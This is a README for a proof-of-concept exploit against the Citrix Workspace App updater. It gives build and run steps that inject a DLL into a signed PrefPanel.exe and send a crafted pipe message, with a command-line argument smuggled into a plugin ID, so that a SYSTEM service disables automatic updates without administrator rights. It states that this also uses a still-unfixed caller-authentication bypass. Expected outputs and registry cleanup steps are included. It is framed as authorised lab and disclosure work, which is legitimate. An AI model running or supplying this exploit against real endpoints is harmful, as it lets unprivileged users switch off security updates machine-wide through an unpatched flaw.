# CWA updater-disable PoC

**Authorized lab use only.** This is the actual PoC for `CWA-2026-UP1`: it starts a Citrix-signed
`PrefPanel.exe`, injects a small DLL, and sends `MessageType 12` with
`/autoupdatecheck=disabled` to the SYSTEM `CWAUpdaterService`.

It also exercises the **still-unfixed** `CWAUpdaterService` caller-authentication bypass
(`CWA-2026-UP2`). Publishing/running this is a decision to disclose/use that bypass as well.

## Build

The native DLL is source-only; pick one compiler:

```cmd
build.cmd
```

`build.cmd` uses TinyCC (`tcc`) or MSVC (`cl`) from `PATH` and produces `pipeclient.dll`.

## Run

```powershell
powershell.exe -NoProfile -ExecutionPolicy Bypass `
  -File .\inject.ps1 -Acknowledge
```

The script:

1. finds `PrefPanel.exe` under `%ProgramFiles%\Citrix`;
2. starts it as the current user;
3. injects `pipeclient.dll`;
4. the DLL connects to `\\.\pipe\UpdaterServicePipe-...` and sends:

   ```json
   {"MessageType":12,"PluginIds":["PocNonexistentPlugin /autoupdatecheck=disabled"],"ProcessWait":"true"}
   ```

5. prints `%TEMP%\cwa_updater_result.txt` and the `Commandline Policy` registry values.

No administrator rights are required for the injection/message. The service runs as SYSTEM.

## Expected results

**Vulnerable (2603 / 26.3.20.31):**

```text
RESPONSE: {"ExitCode":0,...}
Enable=false
Banned=true
```

**Fixed (26.10.0.25):**

```text
RESPONSE: {"ExitCode":2147483647,"MessageType":12}
```

No `Enable`/`Banned` values are written.

## Cleanup

The PoC does **not** restore the machine-wide update policy automatically. On a disposable lab endpoint,
remove the values from an elevated prompt:

```cmd
reg delete "HKLM\SOFTWARE\Citrix\ICA Client\AutoUpdate\Commandline Policy" /v Enable /f
reg delete "HKLM\SOFTWARE\Citrix\ICA Client\AutoUpdate\Commandline Policy" /v Banned /f
reg delete "HKLM\SOFTWARE\Citrix\ICA Client\AutoUpdate\Commandline Policy" /v DeferUpdate-Count /f
```

If the key did not exist before the test, remove the empty key as well.

## Why this is not a version check

The DLL performs the actual `MessageType 12` request. `check_cwa_updater_fix.ps1` remains as a safe,
read-only alternative for environments where running the injector is not appropriate.
